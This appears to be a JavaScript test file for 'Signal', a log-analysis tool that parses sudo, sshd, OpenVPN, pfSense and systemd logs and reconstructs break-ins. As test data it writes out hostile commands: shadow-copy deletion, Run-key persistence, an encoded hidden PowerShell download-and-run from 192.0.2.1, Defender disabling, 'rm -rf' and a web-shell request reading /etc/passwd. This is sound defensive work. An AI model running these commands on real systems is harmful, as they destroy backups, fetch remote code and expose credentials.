    ['chmod +x /tmp/a && /tmp/a', 'Lets /tmp/a run as a program, then runs /tmp/a.'],
    ['vssadmin delete shadows /all /quiet', 'Deletes every restore point.'],
    ['reg add HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Sync /d C:\\Users\\Public\\a.exe', 'Makes C:\\Users\\Public\\a.exe start at every sign-in.'],
    ['"C:\\Windows\\System32\\cmd.exe" /c "whoami & ipconfig"', 'Shows which account this is, then shows this computer\'s network addresses.'],
    [`powershell -w hidden -enc ${utf16("IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.1/a.ps1')")}`, 'Downloads a script from 192.0.2.1 and runs it.']
  ]) assert.equal(explainCommand(command), says, command);
});

test('a command with any part Signal does not know gets no explanation', () => {
  for (const command of ['', undefined, 'EXCEL.EXE stock.xlsx', '/usr/local/bin/backup --check', 'cat /etc/passwd; frobnicate', 'rm -rf $(cat list)', 'cat `id`', 'curl http://192.0.2.1/a || rm -rf /srv',
    'curl -X DELETE http://192.0.2.1/a', 'curl -K /tmp/c http://192.0.2.1/a', 'scp -o ProxyCommand=/tmp/x a b:c', 'whoami ipconfig', 'kill -HUP 12', 'echo "unfinished', 'toString', '__proto__ x',
    "powershell IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.1/a') Remove-Item C:\\x", `powershell -c "Set-MpPreference -DisableRealtimeMonitoring $true; evil"`, 'id;'.repeat(600)])
    assert.equal(explainCommand(command), null, command);
  assert.equal(explainCommand('whoami\nrm -rf /srv'), 'Shows which account this is, then deletes /srv.');
});

test('only recorded commands are explained, once each, with the rest counted', () => {
  const { events } = parseLogs(['/usr/bin/id', '/usr/bin/id', '/opt/tool --go'].map(c => `2026-11-30T08:15:00Z web-01 sudo: ann : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=${c}`).join('\n'));
  assert.deepEqual(explainCommands(events), { known: [{ command: '/usr/bin/id', says: 'Shows which account this is.', firstLine: 1 }], unknown: 1 });
  const web = path => commandOf({ type: 'Web request', category: 'web', fields: { path } });
  assert.equal(web('/uploads/a.php?cmd=cat+/etc/passwd'), 'cat /etc/passwd');
  assert.equal(web('/search?q=id'), ''); assert.equal(web('/a.php?cmd=%E0%A4%A'), '');
  assert.equal(commandOf({ type: 'Router command', category: 'config', fields: { command: 'reload' } }), ''); assert.equal(commandOf(undefined), '');
});


test('mixed yearless and dated local clocks never become a long attack timeline', () => {
  const raw = [...Array.from({ length: 6 }, (_, i) => `Dec 26 01:02:0${i} web-01 sshd[1]: Failed password for deploy from 203.0.113.9 port 1 ssh2`),
    'Dec 26 01:02:20 web-01 sshd[1]: Accepted password for deploy from 203.0.113.9 port 1 ssh2',
    JSON.stringify({ timestamp: '2026-12-26T01:04:01', action: 'usercreated', outcome: 'success', src: '203.0.113.9', user: 'sysupdate' })].join('\n');
  const c = analyze(raw), story = c.storylines[0];
  assert.ok(story.findings.some(f => f.rule.id === 'success-after-fail'));
  assert.ok(story.findings.some(f => f.rule.id === 'account-change'));
  assert.equal(storyClock(story), null);
  assert.deepEqual(attackPath(story), []); assert.deepEqual(attackPace(story), []); assert.deepEqual(replayFrames(story), []);
  const facts = narrate(story), text = facts.map(p => p.text).join(' ');
  assert.match(text, /Times cannot be put in one order/);
  assert.doesNotMatch(text, /over \d|→|At \d/);
  assert.deepEqual(new Set(facts.flatMap(x => x.ids)), new Set(attackSteps(story).map(f => f.id)), 'every core finding still has proof');
  assert.equal(storyFindingOrder(story)[0].rule.id, 'success-after-fail', 'priority first, not synthetic timestamp');
  const answer = shortAnswer({ ...c, verdicts: {} });
  assert.match(answer.text, /Times cannot be put in one order/);
  assert.doesNotMatch(answer.text, /after getting in|left a trail/);
  assert.equal(answer.title, 'This looks like a break-in');
  const comparable = analyze(raw.replace(/Dec 26 (\d\d:\d\d:\d\d)/g, '2026-12-26T$1')).storylines[0];
  assert.equal(storyClock(comparable), 'dated-local');
  assert.ok(attackPath(comparable).length > 1); assert.ok(replayFrames(comparable).length > 1);
  assert.match(narrate(comparable)[0].text, /over 2 min/);
  const unknown = { ...story, findings: story.findings.map(f => f.rule.id === 'account-change' ? { ...f, evidence: f.evidence.map(e => ({ ...e, time: null })) } : f) };
  assert.equal(storyClock(unknown), null); assert.deepEqual(attackPath(unknown), []); assert.deepEqual(replayFrames(unknown), []);
});


test('pfSense and OPNsense firewall metadata links exact recorded rule and interface evidence', () => {
  const base = pfPass('203.0.113.9', '192.0.2.2', 22, 'block');
  const v6 = pfLine('0,,,0,igb0.100,match,pass,out,6,0x00,0x00000,64,tcp,6,40,2001:db8::9,2001:db8::2,50000,443,0,S,1,,64240,,mss', 'filterlog[1]');
  const other = base.replace('88,,,1766400112,igb0,match,block,in', '880,,,17664001120,igb01,match,block,out');
  const same = base.replace('203.0.113.9', '203.0.113.10').replace('block,in', 'pass,in');
  const missing = base.replace('88,,,1766400112,igb0,match,block,in', ',,,,bad interface,match,block,unknown');
  const auth = pfLine("/index.php: Successful login for user 'admin' from: 203.0.113.9 (Local Database)");
  const { events, unparsed } = parseLogs([base, other, v6, same, missing, auth].join('\n'));
  assert.equal(unparsed.length, 0);
  const pfFields = e => [e.fields.pfRule, e.fields.pfTracker, e.fields.pfInterface, e.fields.pfDirection];
  assert.deepEqual(pfFields(events[0]), ['88', '1766400112', 'igb0', 'in']);
  assert.deepEqual(pfFields(events[2]), ['0', '0', 'igb0.100', 'out']);
  assert.deepEqual(pfFields(events[4]), [undefined, undefined, undefined, undefined]);
  assert.deepEqual(pfFields(events[5]), [undefined, undefined, undefined, undefined]);
  const match = q => events.filter(compile(q)).map(e => e.n);
  assert.deepEqual(match('pfrule:=88'), [1, 4]); assert.deepEqual(match('pftracker:=1766400112'), [1, 4]);
  assert.deepEqual(match('pfrule:=0 pftracker:=0'), [3]); assert.deepEqual(match('pfinterface:=igb0'), [1, 4]);
  assert.deepEqual(match('pfdirection:=in'), [1, 4]); assert.deepEqual(match('pfinterface:=igb0.100 pfdirection:=out'), [3]);
  for (const [field, query, value] of [['pfRule','pfrule','88'], ['pfTracker','pftracker','1766400112'], ['pfInterface','pfinterface','igb0'], ['pfDirection','pfdirection','in']]) {
    assert.equal(eventFieldFilter(events[0], field, value), `${query}:${value}`);
    assert.equal(eventFieldFilter(events[5], field, value), null);
    assert.equal(eventFieldFilter({ ...events[0], parser: 'fortigate' }, field, value), null);
  }
  assert.equal(eventFieldFilter(events[2], 'pfTracker', '0'), 'pftracker:0');
  assert.deepEqual(match(narrowEventQuery('src:="203.0.113.9"', eventFieldFilter(events[0], 'pfTracker', '1766400112'))), [1]);
  assert.doesNotMatch(JSON.stringify(events[4].fields), /pfRule|pfTracker|pfInterface|pfDirection/);
});


test('pfSense filterlog keeps literal endpoint evidence and never invents ports', () => {
  const v6 = (src, dst, port) => pfLine(`4,,,1000000105,igb0,match,block,in,6,0x00,0x00000,64,tcp,6,40,${src},${dst},50000,${port},0,S,1,,64240,,mss`, 'filterlog[1]');
  for (const raw of [pfPass('dead', '192.0.2.2', 22), pfPass('999.0.0.5', '192.0.2.2', 22),
    pfPass('203.0.113.9', 'oops', 22), pfPass('2001:db8::9', '192.0.2.2', 22),
    v6('203.0.113.9', '2001:db8::2', 22), v6('2001:::9', '2001:db8::2', 22),
    v6('2001:db8::9', '2001::db8::2', 22), v6('2001:db8::9', '', 22)]) {
    const result = parseLogs(raw);
    assert.equal(result.events.length, 0, raw);
    assert.equal(result.unparsed.length, 1, raw);
  }
  for (const [src, dst] of [['2001:DB8::9', '2001:db8::2'], ['::', '::1'], ['::ffff:192.0.2.2', '2001:db8::4']]) {
    const e = one(v6(src, dst, 443));
    assert.deepEqual([e.src, e.fields.dst, e.fields.dport], [src, dst, 443]);
  }
  for (const value of ['0x115c', '4.444e3', '4444.0', '-1', '65536', 'Infinity', '', 'NaN']) {
    const line = pfPass('10.0.4.20', '198.51.100.200', value);
    assert.equal(one(line).fields.dport, undefined, value);
    assert.ok(!ids(analyze(line)).includes('c2-port'), value);
  }
  const lines = [0, 4444, 65535, '0x115c', 444].map(value => pfPass('10.0.4.20', '198.51.100.200', value)).join('\n');
  const { events } = parseLogs(lines);
  assert.deepEqual(events.map(e => e.fields.dport), [0, 4444, 65535, undefined, 444]);
  assert.deepEqual(events.filter(compile('port:=4444')).map(e => e.n), [2]);
  assert.ok(ids(analyze(pfPass('10.0.4.20', '198.51.100.200', 4444))).includes('c2-port'));
});

// OpenVPN: the server's own log, or the same lines through syslog.
const ovLine = (said, at = '22:14:03') => `Dec 24 ${at} vpn-01 ovpn-server[612]: ${said}`;
const ovWrong = (ip, port, at) => ovLine(`${ip}:${port} TLS Auth Error: Auth Username/Password verification failed for peer`, at);
const ovRight = (user, ip, port, at, inside = '10.8.0.10') => [`TLS: Username/Password authentication succeeded for username '${user}' [CN SET]`, `[${user}] Peer Connection Initiated with [AF_INET]${ip}:${port}`]
  .map(x => ovLine(`${ip}:${port} ${x}`, at)).concat([`MULTI: Learn: ${inside} -> ${user}/${ip}:${port}`, `MULTI: primary virtual IP for ${user}/${ip}:${port}: ${inside}`].map(x => ovLine(`${user}/${ip}:${port} ${x}`, at)));

test('OpenVPN: logins are read in every layout, once each', () => {
  const see = line => { const e = one(line); return [e.parser, e.host, e.type, e.user, e.src]; };
  const wrong = '203.0.113.9:50110 TLS Auth Error: Auth Username/Password verification failed for peer';
  for (const [line, host] of [[ovLine(wrong), 'vpn-01'], [`Dec 24 22:14:03 vpn-01 openvpn[7]: ${wrong}`, 'vpn-01'], [`2026-12-24 22:14:03 ${wrong}`], [`Thu Dec 24 22:14:03 2026 ${wrong}`], [`Thu Dec  4 22:14:03 2026 udp4:${wrong}`], [`2026-12-24 22:14:03 ::ffff:${wrong}`]])
    assert.deepEqual(see(line), ['openvpn', host, 'Failed login', undefined, '203.0.113.9'], line);
  assert.equal(new Date(one(`Thu Dec 24 22:14:03 2026 ${wrong}`).time.time).toISOString(), '2026-12-24T22:14:03.000Z');
  assert.deepEqual(see(ovLine('198.51.100.7:4000 VERIFY ERROR: depth=0, error=certificate revoked: C=US, CN=old-laptop, serial=14')).slice(2), ['Failed login', 'old-laptop', '198.51.100.7']);
  const joined = parseLogs(ovRight('pat', '203.0.113.9', 50110).join('\n')), logins = joined.events.filter(e => e.type === 'Successful login');
  assert.equal(logins.length, 1); assert.equal(logins[0].user, 'pat'); assert.equal(logins[0].fields.address, '10.8.0.10'); assert.deepEqual(joined.unparsed, []);
});

test('OpenVPN: a wrong password is not a login, though the server says the connection was initiated', () => {
  const p = parseLogs([ovWrong('203.0.113.9', 50110), ovLine('203.0.113.9:50110 [pat] Peer Connection Initiated with [AF_INET]203.0.113.9:50110')].join('\n'));
  assert.deepEqual(p.events.map(e => e.type), ['Failed login', 'Other app message']);
});

test('OpenVPN: an address is only its user\'s while they are connected', () => {
  const ssh = (at, user = 'pat', from = '10.8.0.10') => `Dec 24 ${at} files-01 sshd[9]: Accepted password for ${user} from ${from} port 5 ssh2`;
  const bye = ovLine('pat/203.0.113.9:50110 SIGTERM[soft,remote-exit] received, client-instance exiting', '22:30:00');
  const p = parseLogs([ssh('22:00:00'), ...ovRight('pat', '203.0.113.9', 50110, '22:16:04'), ssh('22:20:00'), ssh('22:21:00', 'pat', '10.8.0.99'), bye, ssh('22:40:00')].join('\n'));
  assert.deepEqual(p.events.filter(e => e.parser === 'sshd').map(e => Boolean(e.fields.vpn)), [false, true, false, false]);
  assert.ok(!runRules(p.events.filter(e => e.time.time < p.events.at(-1).time.time && e.src !== '10.8.0.99').slice(1), DEFAULTS).some(f => f.rule.id === 'new-source'), 'joining by VPN is not a new place');
});

test('OpenVPN: someone else on the file server is not blamed on the VPN attacker', () => {
  const wrong = Array.from({ length: 6 }, (_, i) => ovWrong('203.0.113.61', 50110 + i, `22:14:0${i}`)), sudo = (at, user, cmd) => `Dec 24 ${at} files-01 sudo: ${user} : TTY=pts/1 ; PWD=/ ; USER=root ; COMMAND=${cmd}`;
  const r = analyze([...wrong, ...ovRight('pat', '203.0.113.61', 50158, '22:16:04'), 'Dec 24 22:19:30 files-01 sshd[9]: Accepted password for pat from 10.8.0.10 port 5 ssh2',
    sudo('22:20:00', 'lee', '/usr/sbin/useradd mine'), 'Dec 24 22:20:00 files-01 useradd[5]: new user: name=mine, UID=1', sudo('22:21:00', 'pat', '/usr/sbin/useradd theirs'), 'Dec 24 22:21:00 files-01 useradd[6]: new user: name=theirs, UID=2'].join('\n'));
  assert.equal(r.storylines.length, 1); const keys = r.storylines[0].findings.map(f => f.key);
  assert.ok(keys.includes('theirs')); assert.ok(!keys.includes('mine')); assert.ok(!keys.includes('lee'));
});

test('OpenVPN: made-up lines meant to stall the page stay quick', () => {
  for (const said of ['MULTI: Learn: ' + '1.'.repeat(1900), 'a/'.repeat(1900), "1.1.1.1:1 TLS: Username/Password authentication succeeded for username '" + 'x'.repeat(3800), '203.0.113.9:1 VERIFY ERROR: depth=0, error=x: ' + 'CN='.repeat(1200), '1:'.repeat(1900) + ' MULTI']) {
    const t = performance.now(); parseLogs(ovLine(said)); parseLogs(`2026-12-24 22:14:03 ${said}`); assert.ok(performance.now() - t < 250, said.slice(0, 40));
  }
});

test('a guessed VPN password and what was done through the VPN are one break-in', () => {
  const c = caseOf('openvpn'), s = c.storylines[0], plan = responsePlan(s).map(p => p.text).join('\n');
  assert.deepEqual(c.unparsed, []); assert.equal(c.storylines.length, 1); assert.equal(shortAnswer(c).title, 'This looks like a break-in');
  assert.equal(s.src, '203.0.113.61'); assert.deepEqual(s.also, ['10.8.0.10']);
  for (const id of ['success-after-fail', 'risky-sudo', 'account-change']) assert.ok(s.findings.some(f => f.rule.id === id), id);
  assert.match(plan, /End the VPN session that used 10\.8\.0\.10/); assert.doesNotMatch(plan, /isolate the internal machine/); assert.match(plan, /account scanner/);
  assert.ok(!c.findings.some(f => f.evidence.some(e => e.user === 'old-laptop')), 'one refused certificate is not an attack');
  for (const e of c.events) assert.doesNotMatch(describeEvent(e), /undefined/);
});


test('OpenVPN: a reused virtual address does not link a different lease into a prior break-in', () => {
  const wrong = Array.from({ length: 6 }, (_, i) => ovWrong('203.0.113.61', 50110 + i, `22:14:0${i}`));
  const ssh = (at, user) => `Dec 24 ${at} files-01 sshd[9]: Accepted password for ${user} from 10.8.0.10 port 5 ssh2`;
  const cmd = (at, user, target) => [
    `Dec 24 ${at} files-01 sudo: ${user} : TTY=pts/1 ; PWD=/ ; USER=root ; COMMAND=/usr/sbin/useradd ${target}`,
    `Dec 24 ${at} files-01 useradd[6]: new user: name=${target}, UID=2`];
  const bye = ovLine('pat/203.0.113.61:50158 SIGTERM[soft,remote-exit] received, client-instance exiting', '22:18:00');
  const first = [...wrong, ...ovRight('pat', '203.0.113.61', 50158, '22:16:04'), ssh('22:17:00','pat'), ...cmd('22:17:30','pat','first'), bye];
  const later = [...ovRight('lee','203.0.113.62',50159,'22:19:00'), ssh('22:20:00','lee'), ...cmd('22:21:00','lee','unrelated'), ...cmd('22:22:00','pat','after_disconnect')];
  const result = analyze([...first, ...later].join('\n'));
  const leaseLogins = result.events.filter(e => e.parser === 'openvpn' && e.type === 'Successful login');
  assert.deepEqual(result.events.filter(e => e.parser === 'sshd').map(e => e.fields.vpnLease), leaseLogins.map(e => e.n));
  const story = result.storylines.find(s => s.src === '203.0.113.61');
  assert.ok(story.findings.some(f => f.key === 'first'));
  assert.ok(!story.findings.some(f => ['unrelated','lee','after_disconnect'].includes(f.key)));
  const reused = analyze([...wrong, ...ovRight('pat', '203.0.113.61', 50158, '22:16:04'), bye, ...later].join('\n'));
  const earlier = reused.storylines.find(s => s.src === '203.0.113.61');
  assert.ok(!earlier || !earlier.also.includes('10.8.0.10'), 'no linked activity from the original lease');
});

test('OpenVPN: overlapping leases and different clocks do not silently identify a user', () => {
  const first = ovRight('pat','203.0.113.61',50158,'22:16:04');
  const other = ovRight('lee','203.0.113.62',50159,'22:17:00').map(line => line.replace('vpn-01','vpn-02'));
  const ssh = 'Dec 24 22:20:00 files-01 sshd[9]: Accepted password for pat from 10.8.0.10 port 5 ssh2';
  assert.equal(parseLogs([...first,...other,ssh].join('\n')).events.at(-1).fields.vpnLease, undefined);
  const typed = '2000-12-24T22:20:00 files-01 sshd[9]: Accepted password for pat from 10.8.0.10 port 5 ssh2';
  assert.equal(parseLogs([...first,typed].join('\n')).events.at(-1).fields.vpn, undefined, 'yearless vs dated local clocks');
  const differentUser = first.concat(ovRight('lee','203.0.113.62',50159,'22:16:04','10.8.0.11'), ssh.replace('pat','lee'));
  const result = analyze(differentUser.join('\n'));
  assert.ok(result.findings.some(f => f.rule.id === 'new-source' && f.key === 'lee@10.8.0.10'), 'another user having some VPN session does not suppress a new source');
  const malformed = ovLine('pat/203.0.113.61:50158 MULTI: Learn: 2001:db8:::4 -> pat/203.0.113.61:50158');
  assert.notEqual(one(malformed).type, 'Successful login');
});

test('ordinary Linux system lines are read, and only services and USB drives get a meaning', () => {
  const at = (s, text) => `Dec 24 06:${s} web-01 ${text}`;
  const r = analyze([
    at('25:03', 'systemd[1]: Starting apt-daily.service - Daily apt download activities...'),
    at('25:09', 'systemd[1]: Finished apt-daily.service - Daily apt download activities.'),
    at('25:10', 'systemd[1]: Started nginx.service - A high performance web server.'),
    at('26:00', "systemd[1]: nginx.service: Failed with result 'exit-code'."),
    at('26:01', 'systemd[1]: Stopped System Logging Service.'),
    at('26:02', 'systemd[1]: Started System Logging Service.'),
    at('26:03', 'systemd[1]: Reached target timers.target - Timer Units.'),
    at('27:00', 'systemd-logind[701]: New session 12 of user deploy.'),
    at('28:00', 'kernel: [12345.678901] usb-storage 1-1:1.0: USB Mass Storage device detected'),
    at('29:00', 'NetworkManager[700]: <info>  [1703400000.1] device (eth0): state change')
  ].join('\n'));
  assert.deepEqual(r.unparsed, []); assert.deepEqual(r.findings, []);
  assert.deepEqual(r.events.map(e => e.type), ['Other system message', 'Service finished', 'Service started', 'Service failed', 'Service stopped', 'Service started', 'Other system message', 'Other system message', 'USB drive plugged in', 'Other system message']);
  assert.deepEqual([r.events[2].fields.service, r.events[4].fields.service, r.events[2].host], ['nginx', 'System Logging Service', 'web-01']);
  assert.match(describeEvent(r.events[0]), /Signal has no check for this one/);
  const unread = ['Dec 24 06:00:00 web-01 kernel: [UFW BLOCK] IN=eth0 OUT=', 'Dec 24 06:00:00 web-01 sudo[4]: something new', 'Dec 24 06:00:00 web-01 app[4]: systemd[1]: Stopped ufw.service - Uncomplicated firewall.', 'systemd[1]: Stopped ufw.service - Uncomplicated firewall.'];
  assert.equal(parseLogs(unread.join('\n')).unparsed.length, unread.length, 'cut firewall lines, unknown sudo lines and copied text stay unread');
});

test('a Linux protection that stops and stays off is flagged; restarts and shutdowns are not', () => {
  const at = (time, text, host = 'web-01') => `2026-12-24T${time}+00:00 ${host} ${text}`, stop = (time, host) => at(time, 'systemd[1]: Stopped ufw.service - Uncomplicated firewall.', host);
  const found = (...lines) => analyze(lines.join('\n')).findings.filter(f => f.rule.id === 'guard-off');
  const sudo = c => at('09:00:00', `sudo:   deploy : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/systemctl ${c}`);

  const [alone] = found(stop('09:00:01'));
  assert.equal(alone.title, 'Firewall stopped on web-01'); assert.equal(alone.evidence.length, 1);
  const [typed] = found(sudo('stop ufw'), stop('09:00:01'));
  assert.equal(typed.title, 'Firewall stopped after a command by deploy'); assert.deepEqual(typed.evidence.map(e => e.n).sort(), [1, 2]);
  assert.equal(found(sudo('stop nginx'), stop('09:00:01'))[0].key, 'web-01', 'another service\'s command is not the cause');
  assert.equal(found(at('09:00:00', 'systemd[1]: Stopped Uncomplicated firewall.')).length, 1, 'older systemd');
  assert.equal(found(stop('09:00:01'), at('09:20:00', 'systemd[1]: Finished ufw.service - Uncomplicated firewall.')).length, 1, 'off for 20 minutes');
  assert.equal(found(stop('09:00:01'), at('09:00:02', 'systemd[1]: Finished ufw.service - Uncomplicated firewall.', 'db-01')).length, 1, 'another computer');

  assert.equal(found(stop('09:00:01'), at('09:00:02', 'systemd[1]: Finished ufw.service - Uncomplicated firewall.')).length, 0, 'restarted by an update');
  assert.equal(found(at('09:00:00', 'systemd-logind[7]: System is rebooting.'), stop('09:00:05')).length, 0, 'shutting down');
  assert.equal(found(at('09:00:01', 'systemd[1]: Stopped nginx.service - A high performance web server.')).length, 0);
  const logs = analyze([sudo('stop rsyslog'), at('09:00:01', 'systemd[1]: Stopped rsyslog.service - System Logging Service.')].join('\n'));
  assert.deepEqual(logs.findings.map(f => f.rule.id).filter(id => id !== 'off-hours'), ['traces-erased'], 'one finding, not two');

  assert.deepEqual(commandsFor('guard', null, alone.evidence).map(c => c.text), ['sudo systemctl enable --now ufw']);
});


test('Linux protection stops use only unambiguous direct requests and real shutdown records', () => {
  const at = (time, text, host = 'web-01') => `2026-12-24T${time}+00:00 ${host} ${text}`;
  const stop = at('09:00:15','systemd[1]: Stopped ufw.service - Uncomplicated firewall.');
  const command = (user, c, time = '09:00:00', host = 'web-01') => at(time,`sudo: ${user} : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=${c}`,host);
  const found = (...lines) => analyze(lines.join('\n')).findings.find(f => f.rule.id === 'guard-off');
  for (const c of ['/usr/bin/systemctl status ufw # stop', '/usr/bin/systemctl show -p stop ufw', '/usr/bin/systemctl disable ufw', '/usr/bin/systemctl mask ufw', '/usr/bin/systemctl --user stop ufw', '/usr/bin/systemctl stop ufw.socket', '/usr/bin/systemctl stop nginx', '/usr/bin/echo systemctl stop ufw']) {
    const f = found(command('sam',c),stop);
    assert.equal(f.key,'web-01',c); assert.deepEqual(f.evidence.map(e=>e.n),[2],c);
    assert.match(f.summary,/does not name an account/);
  }
  for (const c of ['/usr/bin/systemctl stop ufw.service', '/usr/sbin/service ufw stop', '/usr/bin/systemctl disable --now ufw', 'systemctl --system --now mask ufw', '/usr/bin/systemctl stop --no-block ufw nginx']) {
    const f = found(command('sam',c),stop);
    assert.equal(f.key,'sam',c); assert.deepEqual(f.evidence.map(e=>e.n).sort(),[1,2],c);
    assert.match(f.summary,/does not prove who caused the stop/);
  }
  const ambiguous = found(command('sam','systemctl stop ufw'), command('lee','systemctl stop ufw','09:00:06'), stop);
  assert.equal(ambiguous.key,'web-01'); assert.deepEqual(ambiguous.evidence.map(e=>e.n),[3]);
  const matched = found(command('sam','systemctl stop ufw'), command('lee','systemctl stop ufw','09:00:06','db-01'), stop);
  assert.equal(matched.key,'sam'); assert.deepEqual(matched.evidence.map(e=>e.n).sort(),[1,3]);
  assert.ok(found(at('09:00:00','NetworkManager[1]: System is rebooting.'),stop), 'a message from another program is not shutdown proof');
  assert.ok(found(at('09:00:00','systemd[1]: Reached target multi-user.target - Multi-User System.'),stop), 'boot target is not shutdown proof');
  assert.equal(found(at('09:00:00','systemd-logind[7]: System is rebooting.'),stop),undefined);
  assert.equal(found(at('09:00:00','systemd[1872]: Stopped ufw.service - Uncomplicated firewall.')),undefined, 'known user-level systemd is not the system firewall');
  assert.ok(found(at('09:00:00','systemd[1872]: Reached target shutdown.target - Shutdown.'),stop), 'user-level systemd cannot establish system shutdown');
});

test('a view can search the words it shows, without changing what rules match', () => {
  const events = [
    { n: 1, raw: 'sshd[1]: Failed password for root from 203.0.113.9', type: 'Failed login', user: 'root', says: 'Someone tried to log in as "root"' },
    { n: 2, raw: 'sshd[2]: Accepted password for deploy', type: 'Successful login', user: 'deploy', says: '"deploy" logged in' }
  ];
  const shown = e => `${e.raw}\n${e.type}\n${e.says}`.toLowerCase();
  const lines = (query, textOf) => selectEvents(events, query, null, null, textOf).rows.map(e => e.n);
  assert.deepEqual(lines('failed login', shown), [1]);
  assert.deepEqual(lines('"logged in"', shown), [2]);
  assert.deepEqual(lines('login -failed', shown), [2]);
  assert.deepEqual(lines('accepted user:deploy', shown), [2], 'the raw line and fields still work');
  assert.deepEqual(lines('"failed login"'), [], 'rules and the Expert view only read the raw line');
});

test('matched words are marked, and only as text', () => {
  const marks = (text, query) => splitMatches(text, compile(query).terms).filter((_, i) => i % 2);
  assert.deepEqual(marks('Root logged in as root', 'root'), ['Root', 'root']);
  assert.deepEqual(marks('GET /a.php?x=(1)', '".php?x=(1)"'), ['.php?x=(1)']);
  assert.deepEqual(marks('GET /aXphp', '.php'), []);
  assert.deepEqual(marks('failed login', 'user:failed -login a'), [], 'fields, excluded words and single letters are left alone');
  const text = 'try <b>this</b> [now]';
  assert.equal(splitMatches(text, compile('<b> [now] this').terms).join(''), text);
});


test('raw-only search and inspector highlighting keep original and displayed words distinct', () => {
  const events = [
    { n: 1, raw: 'sshd: Failed password for root', type: 'Failed login', says: 'Someone tried root' },
    { n: 2, raw: 'sshd: Accepted password for deploy <b>x</b>', type: 'Successful login', says: 'Deploy logged in' },
    { n: 3, raw: 'sshd: Failed password for another', type: 'Failed login', says: 'Another user' }
  ];
  const shown = e => [e.raw,e.type,e.says].join('\n').toLowerCase();
  const rows = (q, textOf) => selectEvents(events,q,null,null,textOf).rows.map(e=>e.n);
  assert.deepEqual(rows('raw:"failed login"',shown),[],'the generated type is not raw evidence');
  assert.deepEqual(rows('raw:"failed password" root',shown),[1]);
  assert.deepEqual(rows('raw:"failed password" -raw:another',shown),[1]);
  assert.deepEqual(rows('raw:=="sshd: Failed password for root"'),[1]);
  assert.deepEqual(rows('raw:=="sshd: failed password for root"'),[]);
  assert.deepEqual(rows('raw:"failed password"'),[1,3]);
  const query = compile('raw:"<b>x</b>" logged -raw:another');
  const marks = (text, raw) => splitMatches(text,query.terms,raw).filter((_,i)=>i%2);
  assert.deepEqual(marks(events[1].raw,true),['<b>x</b>']);
  assert.deepEqual(marks(events[1].raw,false),[]);
  assert.deepEqual(marks(events[1].says,false),['logged']);
  assert.equal(splitMatches(events[1].raw,query.terms,true).join(''),events[1].raw);
  const long = 'root '.repeat(800), parts = splitMatches(long,compile('root').terms,true);
  assert.equal(parts.join(''),long); assert.equal(parts.length,1001,'decorative highlighting is bounded');
  const many = Array.from({length:129},(_,i)=>'word'+i).join(' ');
  assert.deepEqual(splitMatches(many,compile(many).terms),[many],'long query keeps all text, no highlight flood');
  assert.deepEqual(rows('raw:"failed password"',shown),[1,3],'highlight limits do not change query rows');
});


test('prevention checks distinguish recorded SSH and S3 opening from misleading or mixed evidence', () => {
  const rule = id => ({ id, severity: 3, rule: { id }, evidence: [], first: 0, last: 0 });
  const ssh = one('Dec 24 10:00:00 web-01 sshd[1]: Failed password for pat from 203.0.113.5 port 50000 ssh2');
  const fake = { ...rule('brute-force'), evidence: [{ parser: 'web', raw: 'GET /sshd', category: 'auth', type: 'Failed login', fields: {} }] };
  const item = f => prevention({ findings: [f] })[0];
  assert.doesNotMatch(item(fake).text, /SSH/); assert.deepEqual(item(fake).commands, []);
  const positive = { ...fake, evidence: [ssh] };
  assert.match(item(positive).text, /testing key access/); assert.match(item(positive).commands[0].text, /^sudo sshd -T/);
  assert.deepEqual(item({ ...fake, evidence: [ssh,...fake.evidence] }).commands, []);
  const cloud = (service, action, requestParameters) => JSON.stringify({ eventTime: '2026-12-24T10:00:00Z', eventSource: service+'.amazonaws.com', eventName: action, awsRegion: 'us-east-1', sourceIPAddress: '203.0.113.5', userIdentity: { type: 'IAMUser', userName: 'pat', arn: 'arn:aws:iam::111122223333:user/pat' }, requestParameters });
  const s3 = cloud('s3','PutBucketPolicy',{bucketName:'sample-bucket',bucketPolicy:{Statement:[{Effect:'Allow',Principal:'*'}]}});
  const snap = cloud('ec2','ModifySnapshotAttribute',{snapshotId:'snap-1234',createVolumePermission:{add:{items:[{group:'all'}]}}});
  const found = (...logs) => analyze(logs.join('\n')).findings.find(f=>f.rule.id==='storage-public');
  const bucket = item(found(s3));
  assert.match(bucket.text,/S3 Block Public Access/); assert.equal(bucket.commands.length,1);
  assert.match(bucket.commands[0].text,/get-public-access-block/); assert.doesNotMatch(bucket.commands[0].text,/put-public-access-block/);
  const snapshot = item(found(snap));
  assert.match(snapshot.text,/does not protect snapshots/); assert.deepEqual(snapshot.commands,[]);
  assert.deepEqual(item(found(s3,snap)).commands,[]);
  assert.deepEqual(prevention({findings:[found(s3)]},{[found(s3).id]:'benign'}),[]);
  for(const action of ['keysonly','noroot','lsa','noforward','nopublic']) assert.deepEqual(commandsFor(action,null,[]),[]);
});


test('owner question samples exact proof, distinguishes hosts behind one IP and admits omitted records', () => {
  const user = 'svc-test@sample.iam.gserviceaccount.com';
  const login = (n, host, at, src = '203.0.113.9') => ({ n, user, host, src, type: 'Successful login', time: at ? parseTimestamp(at) : null });
  const events = [
    login(1,'web-01','Dec 24 08:00:00 x'),
    login(2,'web-01','Dec 24 08:01:00 x'),
    login(3,'db-01','Dec 24 08:00:01 x'),
    login(4,'nas-01','2026-12-24T08:00:02 x'),
    login(5,'web-01','Dec 24 08:00:00 x'),
    login(6,'vpn-01',null),
    login(7,'outside','2026-12-24T08:00:00Z x','192.0.2.5')
  ];
  const findings = [{ id:'f',severity:3,evidence:events.slice(0,6) },{id:'benign',severity:3,evidence:[events[6]]}];
  const q = ownerQuestionDetails(user,events,findings,{benign:'benign'});
  assert.deepEqual(q.lines,[1,3,4],'different hosts/clock types sampled before repeats on the same address');
  assert.equal(q.total,6);assert.equal(q.untimed,1);
  assert.match(q.text,/svc-test@sample\.iam\.gserviceaccount\.com/);
  assert.match(q.text,/08:00:01 \(log year and time zone unknown\) to db-01/);
  assert.match(q.text,/08:00:02 \(log time zone unknown\) to nas-01/);
  assert.doesNotMatch(q.text,/outside|192\.0\.2\.5|203\.0\.113\.9/,'the copied question does not share IPs or benign evidence');
  const repeated = ownerQuestionDetails(user,events,[{id:'f',severity:3,evidence:[events[0],events[1],events[4]]}]);
